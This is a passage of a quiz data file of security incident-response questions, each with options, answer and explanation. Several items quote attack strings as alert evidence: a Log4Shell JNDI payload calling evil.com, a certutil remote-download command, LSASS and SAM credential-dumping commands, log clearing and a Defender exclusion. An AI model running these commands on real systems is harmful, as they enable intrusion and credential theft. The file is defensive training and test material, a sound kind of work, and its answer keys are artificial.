      body: "Thank you to everyone who used the Report Phish button during this week's awareness exercise. No further action required.",
      answer: "Legitimate",
      why: "Authentic wrap-up message from the internal SOC domain with zero links."
    }
  ],
  breach: [
        {
      prompt: "EDR alerts show a workstation encrypting files with a '.locked' extension and spawning vssadmin.exe to delete shadow copies. What is your FIRST containment step?",
      options: [
        "Isolate the host from the network via EDR immediately",
        "Reboot the workstation into Windows Safe Mode right away",
        "Delete the encrypted files and run Windows Update checks",
        "Email the user asking which suspicious links they clicked"
      ],
      answer: "Isolate the host from the network via EDR immediately",
      why: "Network isolation immediately stops ransomware from spreading laterally across SMB shares while preserving volatile memory."
    },
    {
      prompt: "A developer accidentally pushed a live AWS IAM Secret Access Key to a public GitHub repository 5 minutes ago. What should you do FIRST?",
      options: [
        "Revoke the leaked IAM key immediately and audit CloudTrail",
        "Delete the recent Git commit and force-push history changes",
        "Switch the public GitHub repository visibility to private now",
        "Wait to see if AWS Billing triggers an anomaly threshold"
      ],
      answer: "Revoke the leaked IAM key immediately and audit CloudTrail",
      why: "Bots scrape public commits within seconds; making the repo private or rewriting Git history does not invalidate a leaked key."
    },
    {
      prompt: "SIEM logs show 4,500 failed SSH login attempts from a foreign IP against a bastion host, followed by ONE successful login as 'deploy'. What is the immediate priority?",
      options: [
        "Block the IP, disable the account, and kill active sessions",
        "Change the SSH listening port from 22 to 2222 next week",
        "Enable verbose debug logging and monitor traffic for 24 hours",
        "Run an external vulnerability scan against the bastion host"
      ],
      answer: "Block the IP, disable the account, and kill active sessions",
      why: "The attacker already succeeded; you must terminate their active session and lock the compromised account right away."
    },
    {
      prompt: "An employee reports clicking a phishing link and entering their SSO password, then approving an unexpected MFA push notification. What is your first action?",
      options: [
        "Revoke all active SSO sessions and reset their password now",
        "Run a full endpoint antivirus scan on their mobile phone",
        "Add the phishing sender domain to email spam blocklists",
        "Ask the user to update their password tomorrow morning"
      ],
      answer: "Revoke all active SSO sessions and reset their password now",
      why: "Resetting a password alone often leaves existing OAuth/session cookies active; you must explicitly revoke active sessions."
    },
    {
      prompt: "WAF alerts show a web server receiving payloads containing '${jndi:ldap://evil.com}' in the User-Agent header, followed by outbound LDAP connections. What happened?",
      options: [
        "Log4Shell (Log4j) JNDI injection exploitation in progress",
        "Boolean-based SQL Injection dumping the customer table",
        "Cross-Site Request Forgery hijacking admin preferences",
        "Local VLAN ARP spoofing intercepting internal packets"
      ],
      answer: "Log4Shell (Log4j) JNDI injection exploitation in progress",
      why: "The '${jndi:ldap://...}' string in headers with outbound LDAP callbacks is the hallmark of CVE-2021-44228 (Log4Shell)."
    },
    {
      prompt: "A critical zero-day vulnerability is announced for your internet-facing VPN appliance, and no vendor patch exists yet. What is the best immediate mitigation?",
      options: [
        "Apply vendor mitigations and restrict management interfaces",
        "Disable appliance logging to preserve memory and CPU cycles",
        "Wait until the official firmware patch releases next month",
        "Turn off MFA prompts so remote staff reconnect faster"
      ],
      answer: "Apply vendor mitigations and restrict management interfaces",
      why: "When no patch exists, compensating controls like disabling vulnerable features and restricting access reduce the attack surface."
    },
    {
      prompt: "During an investigation, you find a rogue scheduled task on a Windows server running PowerShell with '-EncodedCommand' every 15 minutes. Which IR phase removes it?",
      options: [
        "Eradication phase removing attacker persistence artifacts",
        "Preparation phase building baseline security playbooks",
        "Identification phase triaging initial alert telemetry",
        "Lessons Learned phase documenting post-incident reviews"
      ],
      answer: "Eradication phase removing attacker persistence artifacts",
      why: "Removing persistence mechanisms like malicious scheduled tasks is part of Eradication after containment."
    },
    {
      prompt: "DNS logs reveal a workstation making thousands of TXT record queries to 'data.sub1.sub2.c2tunnel.net' with long base64-encoded subdomains. What is occurring?",
      options: [
        "Covert DNS tunneling for C2 or data exfiltration traffic",
        "Standard Windows Update peer-to-peer content delivery",
        "Routine DHCP IP address lease renewal broadcasts",
        "Automated NTP network clock synchronization queries"
      ],
      answer: "Covert DNS tunneling for C2 or data exfiltration traffic",
      why: "High-volume, high-entropy subdomains querying TXT records is classic DNS tunneling for C2 or exfiltration."
    },
    {
      prompt: "An attacker compromises a low-privilege web service account and uses 'sudo -l' to discover they can run '/usr/bin/vim' as root without a password. What technique is this?",
      options: [
        "Privilege Escalation abusing misconfigured sudo rules",
        "Initial Access exploiting a public-facing web portal",
        "Active Reconnaissance scanning external IP ranges",
        "Resource Development staging external C2 domains"
      ],
      answer: "Privilege Escalation abusing misconfigured sudo rules",
      why: "Abusing misconfigured sudo permissions to move from a service user to root is Privilege Escalation."
    },
    {
      prompt: "Your public-facing e-commerce site is hit with 120 Gbps of UDP traffic saturating your ISP link. Which control best mitigates this?",
      options: [
        "Upstream ISP or CDN DDoS scrubbing and traffic filtering",
        "Enforcing longer password complexity rules on web logins",
        "Enabling full-disk BitLocker encryption on web servers",
        "Running an authenticated internal vulnerability scan"
      ],
      answer: "Upstream ISP or CDN DDoS scrubbing and traffic filtering",
      why: "Volumetric bandwidth saturation must be absorbed upstream before it reaches your local firewall."
    },
    {
      prompt: "You discover an unauthorized inbox rule on a CFO's email account forwarding all messages containing 'invoice' or 'wire' to an external address. What does this indicate?",
      options: [
        "Business Email Compromise monitoring financial threads",
        "A corrupted local Outlook OST cache file needing repair",
        "Standard executive assistant calendar delegation rules",
        "An expired TLS certificate on the mail relay gateway"
      ],
      answer: "Business Email Compromise monitoring financial threads",
      why: "Attackers set stealth forwarding rules on executive mailboxes to monitor financial threads and hijack payments."
    },
    {
      prompt: "A forensic investigator needs to image a compromised server's hard drive for legal proceedings. What must be done to preserve evidentiary integrity?",
      options: [
        "Use a hardware write-blocker and compute SHA-256 hashes",
        "Copy system folders onto a USB flash drive via Explorer",
        "Run endpoint antivirus cleanup tools prior to imaging",
        "Compress the C: drive into a ZIP archive on the same disk"
      ],
      answer: "Use a hardware write-blocker and compute SHA-256 hashes",
      why: "Write-blockers prevent altering timestamps/sectors, and hashes prove the forensic image matches the original."
    },
    {
      prompt: "EDR flags 'lsass.exe' being accessed by an unsigned binary 'procdump64.exe' in C:\\Temp. What is the attacker attempting?",
      options: [
        "Dumping credentials and hashes from LSASS memory",
        "Clearing historical Windows Security Event Log entries",
        "Adding an inbound firewall exception for remote access",
        "Defragmenting the primary NTFS operating system volume"
      ],
      answer: "Dumping credentials and hashes from LSASS memory",
      why: "Dumping LSASS memory extracts NTLM hashes and Kerberos tickets for credential theft."
    },
    {
      prompt: "A security analyst notices outbound SMB (port 445) connections from an internal workstation to 50 different internal workstations within 10 seconds. What is this behavior?",
      options: [
        "Internal network scanning and lateral movement sweeps",
        "Routine employee web browsing across intranet portals",
        "Standard recursive DNS name resolution lookups",
        "Scheduled cloud backup synchronization tasks"
      ],
      answer: "Internal network scanning and lateral movement sweeps",
      why: "Workstations rarely initiate rapid SMB sweeps across dozens of peers; this indicates worm propagation or lateral scanning."
    },
    {
      prompt: "An S3 bucket containing customer PII was mistakenly set to 'Public Read' for 3 days. How do you determine if anyone accessed the files?",
      options: [
        "Review S3 Server Access Logs and CloudTrail data events",
        "Inspect local Windows Event Viewer logs on workstations",
        "Run an Nmap port scan against the public S3 bucket URL",
        "Enable S3 MFA Delete and assume nobody downloaded files"
      ],
      answer: "Review S3 Server Access Logs and CloudTrail data events",
      why: "S3 access logs and CloudTrail object-level logs record GET requests and source IPs."
    },
    {
      prompt: "A user plugs an unknown USB drive found in the parking lot into their corporate laptop, and it immediately types keystrokes opening PowerShell. What attack is this?",
      options: [
        "BadUSB Human Interface Device keystroke injection",
        "Blind SQL Injection extracting database records",
        "External BGP route hijacking redirecting traffic",
        "Browser UI redressing and iframe clickjacking"
      ],
      answer: "BadUSB Human Interface Device keystroke injection",
      why: "Malicious USB devices emulate Human Interface Devices (keyboards) to inject automated commands at superhuman speed."
    },
    {
      prompt: "After containing and eradicating a malware outbreak, what must happen before returning affected systems to production?",
      options: [
        "Restore clean backups, patch root cause, and monitor",
        "Reconnect all workstations without rotating credentials",
        "Wipe all historical SIEM logs to start with a clean slate",
        "Disable endpoint EDR sensors so apps launch faster"
      ],
      answer: "Restore clean backups, patch root cause, and monitor",
      why: "Recovery requires rebuilding/restoring clean systems and closing the initial entry vector so re-infection doesn't happen."
    },
    {
      prompt: "Security logs show a single user account authenticating from New York at 10:02 AM and from London at 10:09 AM using the same browser user-agent. What is this called?",
      options: [
        "Impossible travel indicating stolen credentials",
        "Split-tunnel VPN routing local internet traffic",
        "Round-robin DNS load balancing across regions",
        "Dynamic SSH local port forwarding tunnels"
      ],
      answer: "Impossible travel indicating stolen credentials",
      why: "Authenticating from two geographically distant locations within an impossible transit window signals stolen credentials or session cookies."
    },
    {
      prompt: "A web application's database error message appears on the live login page when a single quote (') is entered. What is the fastest protective measure while developers fix the code?",
      options: [
        "Deploy a WAF virtual patch rule blocking SQLi patterns",
        "Disable HTTPS encryption on the public web server",
        "Grant the web application database 'sa' admin rights",
        "Hide the browser address bar using frontend CSS rules"
      ],
      answer: "Deploy a WAF virtual patch rule blocking SQLi patterns",
      why: "Virtual patching at the WAF blocks malicious SQL characters immediately while developers implement parameterized queries."
    },
    {
      prompt: "Following a major security incident, the team holds a structured meeting to review what worked, what failed, and how to update playbooks. Which phase is this?",
      options: [
        "Lessons Learned and Post-Incident Review phase",
        "Initial Containment and Network Isolation phase",
        "Detection and Alert Triage Analysis phase",
        "Pre-Attack Threat Weaponization phase"
      ],
      answer: "Lessons Learned and Post-Incident Review phase",
      why: "Documenting timelines, root causes, and improvements occurs in the Post-Incident / Lessons Learned phase."
    },
    {
      prompt: "EDR detects 'reg.exe save hklm\\sam C:\\Windows\\Temp\\sam.save' followed by 'system.save'. What is the attacker doing?",
      options: [
        "Dumping local Windows password hashes from registry",
        "Backing up network printer driver configurations",
        "Repairing corrupted Windows Update registry keys",
        "Enabling BitLocker TPM full-disk drive encryption"
      ],
      answer: "Dumping local Windows password hashes from registry",
      why: "Saving the SAM and SYSTEM registry hives allows offline extraction of local NTLM password hashes."
    },
    {
      prompt: "CloudTrail shows an EC2 instance role suddenly calling 'iam:CreateUser' and 'iam:AttachUserPolicy' for AdministratorAccess. What likely happened?",
      options: [
        "SSRF attack stole IAM credentials from EC2 metadata",
        "An AWS Auto Scaling group launched a healthy node",
        "CloudWatch triggered a routine monthly billing alarm",
        "S3 lifecycle policies archived older audit logs"
      ],
      answer: "SSRF attack stole IAM credentials from EC2 metadata",
      why: "Attackers exploit SSRF to query the EC2 Instance Metadata Service (169.254.169.254) and escalate privileges with the instance's IAM role."
    },
    {
      prompt: "A Kubernetes pod running an outdated web app spawns '/bin/sh' and mounts '/var/run/docker.sock' from the host node. What is the immediate risk?",
      options: [
        "Container escape to full root control of host node",
        "DNS cache poisoning on external public resolvers",
        "Immediate exhaustion of TLS web certificates",
        "Automatic deletion of cloud account billing history"
      ],
      answer: "Container escape to full root control of host node",
      why: "Access to the host's Docker socket allows creating a privileged container mounted to the host filesystem."
    },
    {
      prompt: "Active Directory telemetry shows a single user account requesting Kerberos TGS tickets for 45 different service principal names (SPNs) within 3 seconds. What attack is underway?",
      options: [
        "Kerberoasting harvesting service account TGS hashes",
        "Golden Ticket forgery using the KRBTGT account hash",
        "Volumetric SYN flood denial of service attack",
        "External BGP route hijacking redirecting traffic"
      ],
      answer: "Kerberoasting harvesting service account TGS hashes",
      why: "Rapidly requesting TGS tickets for multiple SPNs allows an attacker to crack service account passwords offline."
    },
    {
      prompt: "Your API gateway logs show a user incrementing '/api/v1/invoices/1041' to '1042', '1043', and '1044' while successfully downloading other customers' PDFs. What vulnerability is being exploited?",
      options: [
        "Broken Object Level Authorization (BOLA / IDOR)",
        "Cross-Site Request Forgery (CSRF) token bypass",
        "Server-Side Template Injection (SSTI) execution",
        "XML External Entity (XXE) local file disclosure"
      ],
      answer: "Broken Object Level Authorization (BOLA / IDOR)",
      why: "Failing to verify that the authenticated user owns the requested object ID lets attackers enumerate records."
    },
    {
      prompt: "An employee gives notice they are joining a competitor and downloads 14 GB of proprietary CAD schematics to a personal Google Drive at 11:30 PM. What is your FIRST step?",
      options: [
        "Suspend account sessions and preserve DLP audit logs",
        "Confront the employee directly without notifying HR",
        "Format the employee's corporate laptop immediately",
        "Post the investigation details in public Slack channels"
      ],
      answer: "Suspend account sessions and preserve DLP audit logs",
      why: "Insider data theft requires halting ongoing exfiltration while preserving forensic evidence for HR and Legal."
    },
    {
      prompt: "A Linux web server's '/etc/ld.so.preload' file was modified to point to '/dev/shm/.libnet.so'. What persistence technique is this?",
      options: [
        "Shared library hijacking and userland rootkit hook",
        "Scheduled root cron job execution persistence",
        "Rogue SSH authorized_keys backdoor injection",
        "Malicious systemd timer service unit creation"
      ],
      answer: "Shared library hijacking and userland rootkit hook",
      why: "'/etc/ld.so.preload' forces every dynamically linked program to load the attacker's malicious shared library first."
    },
    {
      prompt: "During triage, you find an attacker ran 'wevtutil cl Security' and 'wevtutil cl System' on a domain controller. Where can you still find evidence of their lateral movement?",
      options: [
        "Centralized SIEM logs, Sysmon, and firewall telemetry",
        "Nowhere since clearing those logs erases all history",
        "Inside the domain controller's local Recycle Bin",
        "Inside local web browser autocomplete form caches"
      ],
      answer: "Centralized SIEM logs, Sysmon, and firewall telemetry",
      why: "Off-host SIEM forwarding and operational logs like Sysmon/Firewall logs remain intact even if local Windows logs are wiped."
    },
    {
      prompt: "A newly installed npm package in your CI/CD build pipeline makes an outbound HTTP POST containing 'process.env' variables to an unfamiliar IP. What happened?",
      options: [
        "Supply-chain malicious package exfiltrating secrets",
        "Routine npm public registry package health check",
        "Standard TLS certificate pinning validation probe",
        "Automated unit test code coverage metric upload"
      ],
      answer: "Supply-chain malicious package exfiltrating secrets",
      why: "Malicious open-source packages frequently exfiltrate CI/CD environment secrets like AWS keys and npm tokens during install."
    },
    {
      prompt: "EDR alerts on 'certutil.exe -urlcache -split -f http://192.0.2 C:\\Users\\Public\\a.dll'. What is certutil being abused for?",
      options: [
        "Living-off-the-Land ingress remote payload transfer",
        "Renewing an expired internal enterprise TLS cert",
        "Encrypting sensitive files in the Documents folder",
        "Repairing corrupted Active Directory schema objects"
      ],
      answer: "Living-off-the-Land ingress remote payload transfer",
      why: "Attackers abuse built-in signed Windows utilities like certutil.exe to download malicious payloads without bringing their own downloader."
    },
    {
      prompt: "A healthcare clinic's EHR database is encrypted by ransomware, and attackers threaten to publish patient records. What regulatory obligation is triggered alongside recovery?",
      options: [
        "HIPAA breach notification assessment and legal review",
        "Publishing the ransom demand publicly on social media",
        "Paying the ransom using an employee's personal card",
        "Shutting down all clinical patient monitors permanently"
      ],
      answer: "HIPAA breach notification assessment and legal review",
      why: "Double-extortion ransomware involving ePHI triggers statutory breach notification timelines under HIPAA."
    },
    {
      prompt: "Network flow logs show an internal IoT security camera initiating outbound TLS connections every 60.00 seconds to a newly registered domain. What is this pattern called?",
      options: [
        "Periodic Command-and-Control (C2) malware beaconing",
        "Routine local subnet DHCP IP lease broadcasts",
        "Spanning Tree Protocol root bridge election frames",
        "Authoritative secondary DNS zone transfer sync"
      ],
      answer: "Periodic Command-and-Control (C2) malware beaconing",
      why: "Fixed-interval periodic outbound connections from an IoT device strongly indicate C2 check-ins."
    },
    {
      prompt: "An attacker compromises a service principal in Azure/Entra ID and adds a new client secret to it. Why is this dangerous even after you reset user passwords?",
      options: [
        "Attacker retains API access via the rogue app secret",
        "It automatically disables BitLocker on all laptops",
        "It overwrites motherboard BIOS firmware on servers",
        "It forces all internal DNS queries over IPv6 tunnels"
      ],
      answer: "Attacker retains API access via the rogue app secret",
      why: "Adding a secondary credential to an enterprise app or service principal provides persistent, password-independent access."
    },
    {
      prompt: "A user's browser repeatedly prompts for NTLM authentication when visiting a defaced internal page containing '<img src=\"file://198.51.100.9/a.png\">'. What is the attacker capturing?",
      options: [
        "NetNTLMv2 password hashes via SMB coercion",
        "Plaintext credit card numbers from Chrome autofill",
        "Wireless WPA3 enterprise pre-shared passphrases",
        "Hardware TPM cryptographic endorsement keys"
      ],
      answer: "NetNTLMv2 password hashes via SMB coercion",
      why: "Forcing Windows to connect to a remote SMB share sends the user's NetNTLMv2 challenge/response hash for offline cracking or relaying."
    },
    {
      prompt: "You discover an unauthorized 'authorized_keys' entry in '/root/.ssh/' on a production database server. After removing the key, what else MUST you check?",
      options: [
        "Peer servers sharing keys, cron jobs, and processes",
        "Only the server's local display brightness settings",
        "Whether the console USB mouse driver is updated",
        "Saved bookmarks inside the local Firefox profile"
      ],
      answer: "Peer servers sharing keys, cron jobs, and processes",
      why: "Attackers rarely leave only one persistence backdoor and often pivot using keys found on the compromised host."
    },
    {
      prompt: "WAF logs show a single IP sending 15,000 POST requests/minute to '/api/login' using leaked email/password pairs from another breach. What attack is this?",
      options: [
        "Automated credential stuffing using breached pairs",
        "Low-and-slow password spraying across accounts",
        "Local network ARP cache poisoning interception",
        "HTTP session fixation forcing static cookie IDs"
      ],
      answer: "Automated credential stuffing using breached pairs",
      why: "Testing known username-password pairs from third-party breaches at high speed is credential stuffing."
    },
    {
      prompt: "An attacker tests one single password ('Winter2026!') across 2,500 corporate email accounts once every 45 minutes. Why do they space out the attempts?",
      options: [
        "Password spraying to evade account lockout thresholds",
        "Warming up the outbound SMTP mail relay queue",
        "Matching 45-minute Kerberos TGT expiration timers",
        "Preventing DHCP server IP address pool exhaustion"
      ],
      answer: "Password spraying to evade account lockout thresholds",
      why: "Trying one common password across many accounts slowly avoids locking out individual users."
    },
    {
      prompt: "During a breach, you need to collect RAM from a compromised Windows laptop before shutting it down. Why is memory capture critical?",
      options: [
        "It preserves decrypted payloads, sockets, and keys",
        "It permanently wipes rootkits from the motherboard",
        "It automatically patches vulnerable kernel drivers",
        "It converts encrypted NTFS drives into FAT32 volumes"
      ],
      answer: "It preserves decrypted payloads, sockets, and keys",
      why: "Fileless malware and active encryption keys reside in volatile memory and vanish upon reboot."
    },
    {
      prompt: "A cloud storage bucket policy was altered to allow 'Principal: *' with 's3:GetObject'. Which security principle was violated?",
      options: [
        "Principle of Least Privilege restricting access",
        "Separation of Duties splitting admin approvals",
        "Cryptographic Non-Repudiation of user actions",
        "Layered Defense in Depth network segmentation"
      ],
      answer: "Principle of Least Privilege restricting access",
      why: "Granting wildcard public read access violates least privilege by exposing resources to unauthorized principals."
    },
    {
      prompt: "EDR flags 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 644 C:\\Temp\\dump.bin full'. Which process is PID 644 almost certainly?",
      options: [
        "lsass.exe holding Windows credentials in memory",
        "notepad.exe editing a local plain-text document",
        "calc.exe running standard desktop arithmetic",
        "spoolsv.exe managing local network print queues"
      ],
      answer: "lsass.exe holding Windows credentials in memory",
      why: "Abusing comsvcs.dll's MiniDump export is a well-known LOLBin technique to dump LSASS process memory."
    },
    {
      prompt: "An attacker compromises a build server and modifies a software update binary before it is signed with your company's code-signing certificate. What must you do once discovered?",
      options: [
        "Revoke the signing cert, rebuild clean, and notify",
        "Rename the installer package and re-upload to CDN",
        "Continue using the certificate until normal expiry",
        "Disable HTTPS redirects on the download portal"
      ],
      answer: "Revoke the signing cert, rebuild clean, and notify",
      why: "Any binary signed by a compromised certificate can be trusted by OS Gatekeeper/SmartScreen controls until the cert is revoked."
    },
    {
      prompt: "A user approves an OAuth consent prompt for a third-party app named 'MailCleaner' requesting 'Mail.ReadWrite'. How do you remediate this?",
      options: [
        "Revoke the app's OAuth consent grant in your IdP",
        "Clear the user's local browser cache and cookies",
        "Reinstall Microsoft Office on the user's laptop",
        "Reset the user's local Windows desktop wallpaper"
      ],
      answer: "Revoke the app's OAuth consent grant in your IdP",
      why: "OAuth tokens persist independently of user passwords and browser sessions until explicitly revoked in Entra ID / Google Workspace."
    },
    {
      prompt: "Firewall logs show an internal database server attempting to open outbound SSH (port 22) connections to an external IP. What control would have prevented this?",
      options: [
        "Strict egress filtering on database server subnets",
        "Enabling strict pop-up blockers in Chrome browsers",
        "Increasing user password length to 16 characters",
        "Disabling inbound ICMP echo ping responses"
      ],
      answer: "Strict egress filtering on database server subnets",
      why: "Production database servers should have no direct outbound internet access."
    },
    {
      prompt: "Security monitoring detects an attacker creating a new AD user, adding it to 'Domain Admins', and deleting it 2 minutes later after minting a KRBTGT ticket. What persistence is this?",
      options: [
        "Golden Ticket forgery using the KRBTGT hash",
        "Browser Pass-the-Cookie session hijacking",
        "Internal DNS sinkholing of malicious domains",
        "Layer 2 switch MAC address table flooding"
      ],
      answer: "Golden Ticket forgery using the KRBTGT hash",
      why: "Compromising the KRBTGT account hash lets attackers forge arbitrary TGTs valid for years, even after temporary admin accounts are deleted."
    },
    {
      prompt: "A web server is compromised via an unauthenticated file upload flaw allowing 'shell.php' inside '/uploads/'. What is the permanent code-level fix?",
      options: [
        "Validate server-side and block upload script execution",
        "Validate file extensions using frontend JavaScript",
        "Remove the upload page link from the main navbar",
        "Change the CSS styling on the file upload button"
      ],
      answer: "Validate server-side and block upload script execution",
      why: "Client-side checks are trivially bypassed; disabling script execution in upload directories stops web shells."
    },
    {
      prompt: "During an incident, executives demand an immediate root-cause report 15 minutes after containment begins. How should the IR lead respond?",
      options: [
        "Share verified facts so far and set update intervals",
        "Speculate on the threat actor to satisfy leadership",
        "Pause executive updates until next week's review",
        "Halt containment work to write a 30-page report"
      ],
      answer: "Share verified facts so far and set update intervals",
      why: "Clear, factual status updates build trust without locking the team into inaccurate early assumptions."
    },
    {
      prompt: "An attacker exploits an XXE (XML External Entity) flaw in a legacy SOAP API endpoint to read '/etc/passwd'. What parser setting fixes XXE?",
      options: [
        "Disable external entities and DTDs in XML parser",
        "Migrate the SOAP API endpoint from HTTP to FTP",
        "Increase the maximum XML payload size to 100 MB",
        "Enable automatic directory indexing on Apache"
      ],
      answer: "Disable external entities and DTDs in XML parser",
      why: "Disabling Document Type Definitions (DTDs) completely neutralizes XXE file disclosure and SSRF."
    },
    {
      prompt: "You find a rogue Raspberry Pi plugged into an open conference room Ethernet jack running Responder. What network control blocks unauthorized devices on switch ports?",
      options: [
        "IEEE 802.1X port-based network access control",
        "Split-horizon internal and external DNS views",
        "Outbound Port Address Translation (NAT overload)",
        "Static perimeter firewall port forwarding rules"
      ],
      answer: "IEEE 802.1X port-based network access control",
      why: "802.1X authenticates devices via certificates/credentials before granting switch port network access."
    },
    {
      prompt: "A ransomware group exfiltrated 200 GB of data before encrypting servers. Even though you have clean offline backups and refuse to pay, what risk remains?",
      options: [
        "Extortion and public leak of sensitive stolen data",
        "Offline tape backups will automatically self-wipe",
        "Your ISP will permanently revoke your IP allocation",
        "Server CPU clock speeds will stay throttled down"
      ],
      answer: "Extortion and public leak of sensitive stolen data",
      why: "Double-extortion attackers monetize stolen data through leak sites and regulatory pressure even when backups restore availability."
    },
    {
      prompt: "EDR alerts that 'msbuild.exe' spawned from a suspicious folder and initiated network connections. Why do attackers use msbuild.exe?",
      options: [
        "It compiles and runs inline C# payloads in memory",
        "It repairs corrupted Microsoft Outlook PST archives",
        "It compresses historical Windows Security logs",
        "It silently updates workstation graphics drivers"
      ],
      answer: "It compiles and runs inline C# payloads in memory",
      why: "MSBuild is a trusted Microsoft binary capable of executing inline tasks directly in memory."
    }
    ,{
      prompt: "A SaaS application's webhook endpoint accepts unverified JSON payloads from any IP, allowing an attacker to spoof 'payment.succeeded' events. How do you secure webhooks?",
      options: [
        "Verify cryptographic HMAC signatures on webhook headers",
        "Change the webhook URL to use HTTP instead of HTTPS",
        "Accept only GET requests with plaintext query strings",
        "Disable rate limiting rules on the public webhook API"
      ],
      answer: "Verify cryptographic HMAC signatures on webhook headers",
      why: "Validating the shared-secret HMAC signature proves the webhook genuinely originated from the provider."
    },
    {
      prompt: "Telemetry shows an attacker using 'nltest /domain_trusts' and 'net group \"Domain Admins\" /domain' on a compromised workstation. Which MITRE ATT&CK tactic does this represent?",
      options: [
        "Discovery mapping internal domain trusts and groups",
        "Impact destroying availability of critical systems",
        "Exfiltration transferring stolen files out of network",
        "Initial Access breaching perimeter authentication"
      ],
      answer: "Discovery mapping internal domain trusts and groups",
      why: "Enumerating domain trusts and privileged groups maps out the environment during the Discovery phase."
    },
    {
      prompt: "A user's session token is stolen via an XSS vulnerability on a subdomain ('company.com') and used to hijack their account. Which cookie attribute blocks JavaScript access?",
      options: [
        "HttpOnly flag preventing client-side script access",
        "Max-Age attribute setting cookie expiration timers",
        "Path=/ attribute scoping cookies across all routes",
        "Domain=.company.com sharing cookies across subdomains"
      ],
      answer: "HttpOnly flag preventing client-side script access",
      why: "The 'HttpOnly' flag blocks client-side scripts (document.cookie) from accessing sensitive session cookies."
    },
    {
      prompt: "CloudTrail shows 'DeleteBucketEncryption' and 'PutBucketPolicy' followed by rapid 'GetObject' calls from an anonymous Tor exit node. What is happening?",
      options: [
        "Automated cloud bucket exposure and bulk data theft",
        "Routine CDN edge caching warming up static assets",
        "Scheduled disaster recovery failover across regions",
        "Cross-region read-replica database synchronization"
      ],
      answer: "Automated cloud bucket exposure and bulk data theft",
      why: "Making a bucket public and immediately downloading objects via Tor is active cloud data exfiltration."
    },
    {
      prompt: "An attacker gains access to a jump host and uses 'ssh -D 9050 user@jump' to route scanning tools into your internal private subnet. What technique is this?",
      options: [
        "SOCKS proxy pivoting tunneling traffic through host",
        "Layer 2 MAC address spoofing on local switch ports",
        "Remote DNS cache snooping against public resolvers",
        "Kernel TCP SYN cookie flood protection generation"
      ],
      answer: "SOCKS proxy pivoting tunneling traffic through host",
      why: "SSH dynamic port forwarding (-D) creates a local SOCKS proxy to pivot traffic through a compromised host."
    },
    {
      prompt: "Your incident response team receives a threat intelligence feed containing 50 malicious IP addresses linked to an active campaign. What should you do FIRST in your SIEM?",
      options: [
        "Run a retrospective search across historical logs now",
        "Purge all firewall logs older than the past 60 minutes",
        "Email the raw list of 50 IPs to all company employees",
        "Reboot all perimeter routers without saving configs"
      ],
      answer: "Run a retrospective search across historical logs now",
      why: "Blocking IOCs stops future traffic, but retrospective hunting reveals whether a breach already occurred."
    },
    {
      prompt: "A developer stores a database password inside a Docker image layer, then deletes the file in a subsequent 'RUN rm' instruction before pushing. Is the secret safe?",
      options: [
        "No because prior image layers stay readable in history",
        "Yes because RUN rm wipes all earlier image layers",
        "Yes because registries encrypt all container layers",
        "Only if the container image is tagged as latest"
      ],
      answer: "No because prior image layers stay readable in history",
      why: "Docker images are union filesystems; files deleted in later layers can still be extracted from earlier layers."
    },
    {
      prompt: "Windows Defender logs show an attacker added 'C:\\Users\\Public' to the exclusion path list via PowerShell ('Add-MpPreference -ExclusionPath'). Why did they do this?",
      options: [
        "Impair Defenses so staged payloads evade scanning",
        "Accelerate Microsoft Excel macro calculation speeds",
        "Reclaim unused disk space on the system C: drive",
        "Enable isolated Windows Sandbox virtual execution"
      ],
      answer: "Impair Defenses so staged payloads evade scanning",
      why: "Adding folder exclusions blinds endpoint antivirus to malware staged in that directory."
    },
    {
      prompt: "A web application suffers from Server-Side Request Forgery (SSRF) where users input a URL to fetch an avatar. Which destination IP range MUST be blocked?",
      options: [
        "Loopback, RFC1918 private IPs, and cloud metadata IPs",
        "Public content delivery network edge server ranges",
        "Authoritative root DNS servers across the internet",
        "Public Network Time Protocol synchronization pools"
      ],
      answer: "Loopback, RFC1918 private IPs, and cloud metadata IPs",
      why: "Blocking internal and link-local metadata addresses prevents SSRF from pivoting into internal services or cloud credentials."
    },
    {
      prompt: "During a tabletop exercise, your team realizes nobody knows who has authority to take the production website offline during a breach. Which IR element is missing?",
      options: [
        "Defined escalation and containment decision authority",
        "Higher-bandwidth fiber perimeter internet circuits",
        "Additional cold disk storage on the SIEM cluster",
        "Updated heuristic antivirus signature definitions"
      ],
      answer: "Defined escalation and containment decision authority",
      why: "Clear containment decision authority prevents costly hesitation during real incidents."
    },
    {
      prompt: "An attacker compromises a single-sign-on (SSO) identity provider admin account and registers a rogue SAML identity provider trust. What capability does this give them?",
      options: [
        "Golden SAML forging tokens for any federated app",
        "Bypassing physical RFID badge readers at doors",
        "Overclocking server processors remotely via BIOS",
        "Decrypting hardware-accelerated TLS 1.3 wire traffic"
      ],
      answer: "Golden SAML forging tokens for any federated app",
      why: "Controlling SAML signing keys or federation trusts lets attackers mint valid login tokens for any downstream SaaS application."
    },
    {
      prompt: "Sysmon logs show 'wmiprvse.exe' spawning 'cmd.exe' on 12 workstations simultaneously from an admin workstation IP. What is likely occurring?",
      options: [
        "Lateral movement via Windows Management Instrumentation",
        "Routine Windows desktop screensaver timeout locks",
        "Automated group policy desktop wallpaper updates",
        "Local USB plug-and-play printer driver installation"
      ],
      answer: "Lateral movement via Windows Management Instrumentation",
      why: "'wmiprvse.exe' spawning command shells across multiple hosts indicates remote WMI execution."
    },
    {
      prompt: "A critical production server is infected with a rootkit that hooks kernel system calls. Why is cleaning files with antivirus insufficient?",
      options: [
        "Kernel compromise hides artifacts requiring full rebuild",
        "Antivirus engines only scan Linux ext4 partitions",
        "Kernel rootkits automatically self-delete in 24 hours",
        "Rebuilding takes longer than editing registry keys"
      ],
      answer: "Kernel compromise hides artifacts requiring full rebuild",
      why: "Once kernel integrity is compromised, OS tools may lie about files and processes; full bare-metal/VM rebuild is required."
    },
    {
      prompt: "An attacker uses 'arp-scan' and sends spoofed ARP replies claiming their MAC address owns the default gateway IP. What attack is in progress?",
      options: [
        "ARP Spoofing for On-Path traffic interception",
        "Volumetric DNS amplification denial of service",
        "Boolean-based SQL Injection against login forms",
        "Active Directory Kerberoasting ticket extraction"
      ],
      answer: "ARP Spoofing for On-Path traffic interception",
      why: "Poisoning local ARP caches redirects LAN traffic through the attacker's machine."
    },
    {
      prompt: "You discover a hardcoded Stripe secret key ('sk_live_...') inside a public mobile app APK file. Beyond rotating the key, how should mobile apps call paid APIs?",
      options: [
        "Proxy requests through an authenticated backend API",
        "Base64-encode the secret key inside mobile assets",
        "Split the secret string across two separate files",
